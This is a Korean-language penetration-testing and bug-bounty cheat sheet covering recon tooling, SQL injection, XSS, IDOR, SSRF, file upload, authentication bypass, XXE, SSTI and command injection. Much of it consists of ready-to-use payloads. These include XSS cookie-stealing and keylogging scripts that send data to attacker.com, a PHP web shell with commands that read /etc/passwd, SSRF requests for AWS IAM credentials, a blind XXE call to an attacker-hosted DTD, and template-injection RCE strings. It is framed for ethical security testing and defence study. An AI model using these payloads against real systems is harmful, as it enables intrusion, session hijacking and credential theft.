# 실전 화이트해커 스킬

> 연습문제가 아닌 실제 모의해킹/버그바운티 기술

---

## 1. 정보 수집 (Reconnaissance)

### 서브도메인 열거

```bash
# Subfinder - 빠른 서브도메인 수집
subfinder -d target.com -o subdomains.txt

# Amass - 더 깊은 수집
amass enum -d target.com -o amass.txt

# 결과 합치고 중복 제거
cat subdomains.txt amass.txt | sort -u > all_subs.txt

# 살아있는 서브도메인만 필터
cat all_subs.txt | httpx -silent -o alive.txt
```

### 포트 스캔

```bash
# 전체 포트 빠른 스캔
nmap -p- --min-rate=1000 -T4 target.com -oN ports.txt

# 발견된 포트 상세 스캔
nmap -sV -sC -p 22,80,443,8080 target.com -oN details.txt

# 특정 취약점 스캔
nmap --script vuln target.com
```

### 디렉토리/파일 탐색

```bash
# ffuf - 빠른 디렉토리 브루트포스
ffuf -u https://target.com/FUZZ -w common.txt -mc 200,301,302,403

# 확장자 포함
ffuf -u https://target.com/FUZZ -w common.txt -e .php,.bak,.txt,.json

# 재귀적 스캔
feroxbuster -u https://target.com -w common.txt --depth 3

# 백업 파일 찾기
ffuf -u https://target.com/FUZZ -w backup_files.txt
# index.php.bak, config.php.old, .git/config 등
```

### 기술 스택 파악

```bash
# WhatWeb
whatweb target.com

# Wappalyzer (브라우저 확장)
# 페이지 방문하면 자동 탐지

# HTTP 헤더 분석
curl -I https://target.com
# Server: nginx/1.18.0
# X-Powered-By: PHP/7.4
```

### JS 파일 분석

```bash
# JS에서 API 엔드포인트 추출
curl -s https://target.com/main.js | grep -oE '/api/[a-zA-Z0-9/_-]+'

# 숨겨진 경로, 키 찾기
curl -s https://target.com/app.js | grep -iE 'api_key|secret|password|token'

# LinkFinder 사용
python linkfinder.py -i https://target.com/main.js -o cli
```

### 숨겨진 파라미터 찾기

```bash
# Arjun - 파라미터 브루트포스
arjun -u https://target.com/api/user

# 결과 예시
# Found: id, user_id, debug, admin
```

---

## 2. 취약점 공격 기법

### SQL Injection

**수동 탐지:**
```
# 기본 테스트
'
''
`
"
""
' OR '1'='1
' OR '1'='1'--
" OR "1"="1
1' ORDER BY 1--
1' ORDER BY 10--
```

**UNION 공격:**
```sql
# 컬럼 수 파악
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--

# 출력 위치 파악
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--

# 데이터 추출
' UNION SELECT username,password FROM users--

# DB 정보
' UNION SELECT @@version,NULL--           # MySQL
' UNION SELECT version(),NULL--           # PostgreSQL
' UNION SELECT banner,NULL FROM v$version-- # Oracle
```

**Blind SQLi:**
```sql
# Boolean 기반
' AND 1=1--  (참)
' AND 1=2--  (거짓)
' AND SUBSTRING(username,1,1)='a'--

# Time 기반
' AND SLEEP(5)--                          # MySQL
' AND pg_sleep(5)--                       # PostgreSQL
'; WAITFOR DELAY '0:0:5'--                # MSSQL
```

**SQLMap 자동화:**
```bash
# 기본 스캔
sqlmap -u "https://target.com/item?id=1" --batch

# DB 목록
sqlmap -u "https://target.com/item?id=1" --dbs

# 테이블 목록
sqlmap -u "https://target.com/item?id=1" -D shop --tables

# 데이터 덤프
sqlmap -u "https://target.com/item?id=1" -D shop -T users --dump

# POST 요청
sqlmap -u "https://target.com/login" --data="user=test&pass=test"

# Burp 요청 파일 사용
sqlmap -r request.txt --batch

# WAF 우회
sqlmap -u "URL" --tamper=space2comment,between
```

---

### XSS (Cross-Site Scripting)

**기본 페이로드:**
```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<video><source onerror=alert(1)>
```

**필터 우회:**
```html
<!-- 대소문자 -->
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>

<!-- 인코딩 -->
<script>alert&#40;1&#41;</script>
<img src=x onerror=\u0061lert(1)>

<!-- 태그 우회 -->
<svg/onload=alert(1)>
<img src=x onerror="alert(1)"
<script>alert`1`</script>

<!-- 이벤트 핸들러 -->
<details open ontoggle=alert(1)>
<form><button formaction=javascript:alert(1)>
```

**쿠키 탈취:**
```html
<script>
fetch('https://attacker.com/steal?c='+document.cookie)
</script>

<img src=x onerror="location='https://attacker.com/?c='+document.cookie">
```

**키로거:**
```html
<script>
document.onkeypress=function(e){
  fetch('https://attacker.com/log?k='+e.key)
}
</script>
```

---

### IDOR (Insecure Direct Object Reference)

**테스트 방법:**
```
# 숫자 ID
GET /api/users/1001      → 내 정보
GET /api/users/1002      → 타인 정보 (취약!)
GET /api/users/1000      → 관리자?

# UUID도 테스트
GET /api/docs/550e8400-e29b-41d4-a716-446655440000

# 파라미터
GET /invoice?id=INV-001
GET /invoice?id=INV-002

# POST 요청 body
POST /api/transfer
{"from_account": "mine", "to_account": "target", "amount": 100}
→ from_account 변경 시도
```

**자동화:**
```bash
# Burp Intruder
# Payload: 1000-2000 숫자
# Grep: 개인정보 패턴

# ffuf로 ID 브루트포스
ffuf -u https://target.com/api/users/FUZZ -w numbers.txt -mc 200
```

---

### SSRF (Server-Side Request Forgery)

**기본 테스트:**
```
# 내부 서비스
http://127.0.0.1
http://localhost
http://127.0.0.1:22
http://127.0.0.1:3306

# 내부 네트워크
http://192.168.1.1
http://10.0.0.1
http://172.16.0.1

# 클라우드 메타데이터
http://169.254.169.254/latest/meta-data/          # AWS
http://169.254.169.254/metadata/v1/               # DigitalOcean
http://metadata.google.internal/                   # GCP
```

**필터 우회:**
```
# IP 변환
http://2130706433        # 127.0.0.1 10진수
http://0x7f000001        # 127.0.0.1 16진수
http://0177.0.0.1        # 127.0.0.1 8진수
http://127.1             # 축약
http://[::1]             # IPv6

# DNS Rebinding
http://spoofed.burpcollaborator.net

# URL 파싱 혼동
http://attacker.com@127.0.0.1
http://127.0.0.1#@attacker.com
```

**AWS 자격증명 탈취:**
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/[role-name]

# 결과
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "..."
}
```

---

### 파일 업로드 공격

**웹쉘:**
```php
// simple.php
<?php system($_GET['cmd']); ?>

// 사용
https://target.com/uploads/simple.php?cmd=whoami
https://target.com/uploads/simple.php?cmd=cat%20/etc/passwd
```

**확장자 우회:**
```
shell.php.jpg
shell.php.png
shell.pHp
shell.php5
shell.phtml
shell.php%00.jpg      # Null byte
shell.php%0a.jpg      # Newline
shell.php/.           # Path truncation
```

**Content-Type 우회:**
```
Content-Type: image/jpeg
Content-Type: image/png
Content-Type: image/gif

# 매직바이트 + 웹쉘
GIF89a
<?php system($_GET['cmd']); ?>
```

**이미지 내 코드 삽입:**
```bash
# EXIF에 코드 삽입
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
mv image.jpg image.php.jpg
```

---

### 인증 우회

**브루트포스:**
```bash
# Hydra - HTTP POST
hydra -l admin -P passwords.txt target.com http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid"

# Hydra - Basic Auth
hydra -l admin -P passwords.txt target.com http-get /admin

# ffuf
ffuf -u https://target.com/login -X POST \
  -d "user=admin&pass=FUZZ" -w passwords.txt \
  -fc 401
```

**세션 공격:**
```
# 세션 고정
1. 공격자 세션 ID 획득
2. 피해자에게 해당 세션 ID 강제
3. 피해자 로그인 후 공격자가 세션 사용

# 세션 예측
PHPSESSID=1, 2, 3... (순차적이면 취약)

# JWT 조작
# Header를 none으로 변경
{"alg":"none","typ":"JWT"}
# Signature 제거
```

**2FA 우회:**
```
# 응답 조작
{"success": false} → {"success": true}

# 직접 접근
로그인 → 2FA 페이지 → /dashboard 직접 접근

# 브루트포스
000000 ~ 999999 (6자리)
```

---

### 기타 취약점

**XXE:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>&xxe;</foo>

<!-- SSRF via XXE -->
<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">

<!-- Blind XXE -->
<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">
%xxe;
```

**SSTI (Server-Side Template Injection):**
```
# 탐지
{{7*7}}           → 49 출력되면 취약
${7*7}
<%= 7*7 %>
#{7*7}

# Jinja2 RCE
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# Twig RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**Command Injection:**
```bash
# 기본
; id
| id
|| id
& id
&& id
`id`
$(id)

# 우회
;i]d
|i'd'
||i"d"
```

---

## 3. 버그바운티 실전

### 플랫폼

```
HackerOne:    https://hackerone.com
Bugcrowd:     https://bugcrowd.com
Intigriti:    https://intigriti.com
YesWeHack:    https://yeswehack.com
```

### 리포트 작성

```markdown
## 제목
[Critical] SQL Injection in /api/users endpoint

## 요약
/api/users 엔드포인트의 id 파라미터에서 SQL Injection 취약점 발견

## 영향
- 전체 사용자 데이터베이스 탈취 가능
- 관리자 계정 정보 노출
- 데이터 변조/삭제 가능

## 재현 단계
1. https://target.com/api/users?id=1 접속
2. id 파라미터에 ' OR 1=1-- 삽입
3. 모든 사용자 정보 반환됨

## PoC
```
GET /api/users?id=1'+OR+1=1-- HTTP/1.1
Host: target.com
```

## HTTP 요청/응답
[스크린샷 또는 텍스트]

## 권고사항
- Prepared Statement 사용
- 입력값 검증 추가

## CVSS
9.8 (Critical)
```

### 보상금 기준

| 취약점 | 낮음 | 중간 | 높음 |
|--------|------|------|------|
| RCE | $5,000 | $15,000 | $50,000+ |
| SQLi | $1,000 | $5,000 | $15,000 |
| Auth Bypass | $1,000 | $3,000 | $10,000 |
| SSRF | $500 | $2,000 | $5,000 |
| IDOR | $200 | $1,000 | $3,000 |
| XSS | $100 | $500 | $2,000 |

---

## 4. 자동화 도구

### 종합 스캐너

```bash
# Nuclei - 템플릿 기반 스캐너
nuclei -u https://target.com -t cves/
nuclei -u https://target.com -t vulnerabilities/
nuclei -l urls.txt -t exposures/

# Nikto - 웹 취약점 스캐너
nikto -h https://target.com
```

### 워크플로우 자동화

```bash
#!/bin/bash
# recon.sh - 자동화 정보수집

TARGET=$1

echo "[*] Subdomain enumeration"
subfinder -d $TARGET -o subs.txt

echo "[*] Checking alive hosts"
cat subs.txt | httpx -silent -o alive.txt

echo "[*] Port scanning"
nmap -iL alive.txt -p- --min-rate=1000 -oN ports.txt

echo "[*] Directory bruteforce"
for url in $(cat alive.txt); do
    ffuf -u $url/FUZZ -w common.txt -mc 200,301,302 -o ${url//\//_}.json
done

echo "[*] Vulnerability scan"
nuclei -l alive.txt -t cves/ -o vulns.txt
```

---

## 5. 필수 워드리스트

```
SecLists: https://github.com/danielmiessler/SecLists

주요 파일:
- Discovery/Web-Content/common.txt
- Discovery/Web-Content/directory-list-2.3-medium.txt
- Discovery/DNS/subdomains-top1million-5000.txt
- Fuzzing/SQLi/Generic-SQLi.txt
- Fuzzing/XSS/XSS-Cheat-Sheet-PortSwigger.txt
- Passwords/Common-Credentials/10k-most-common.txt
```

---

## 요약: 실전 체크리스트

```
□ 서브도메인 전부 수집했나?
□ 모든 포트 스캔했나?
□ 숨겨진 디렉토리/파일 찾았나?
□ JS 파일 분석했나?
□ 모든 파라미터에 SQLi 테스트했나?
□ 모든 입력에 XSS 테스트했나?
□ 숫자 ID 있으면 IDOR 테스트했나?
□ URL 파라미터 있으면 SSRF 테스트했나?
□ 파일 업로드 있으면 웹쉘 시도했나?
□ 인증 로직 우회 시도했나?
```
